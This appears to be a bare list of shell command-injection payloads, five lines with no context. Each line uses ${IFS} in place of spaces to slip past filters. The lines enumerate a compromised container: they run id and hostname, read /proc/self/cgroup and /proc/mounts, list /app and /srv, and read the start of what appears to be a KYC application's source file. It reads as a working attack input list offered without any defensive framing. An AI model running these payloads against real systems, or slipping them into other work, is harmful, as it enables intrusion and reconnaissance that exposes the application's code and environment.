id;${IFS}hostname;${IFS}echo${IFS}==cgroup;${IFS}cat${IFS}/proc/self/cgroup
echo${IFS}==app;${IFS}ls${IFS}/app${IFS}2>&1${IFS}|${IFS}head${IFS}-5;${IFS}cat${IFS}/app/kyc.py${IFS}2>&1${IFS}|${IFS}head${IFS}-3
echo${IFS}==srv;${IFS}ls${IFS}/srv${IFS}2>&1;${IFS}ls${IFS}/srv/kyc${IFS}2>&1${IFS}|${IFS}head${IFS}-3
echo${IFS}==mounts2;${IFS}head${IFS}-3${IFS}/proc/mounts
echo${IFS}==etc;${IFS}ls${IFS}/etc${IFS}|${IFS}wc${IFS}-l
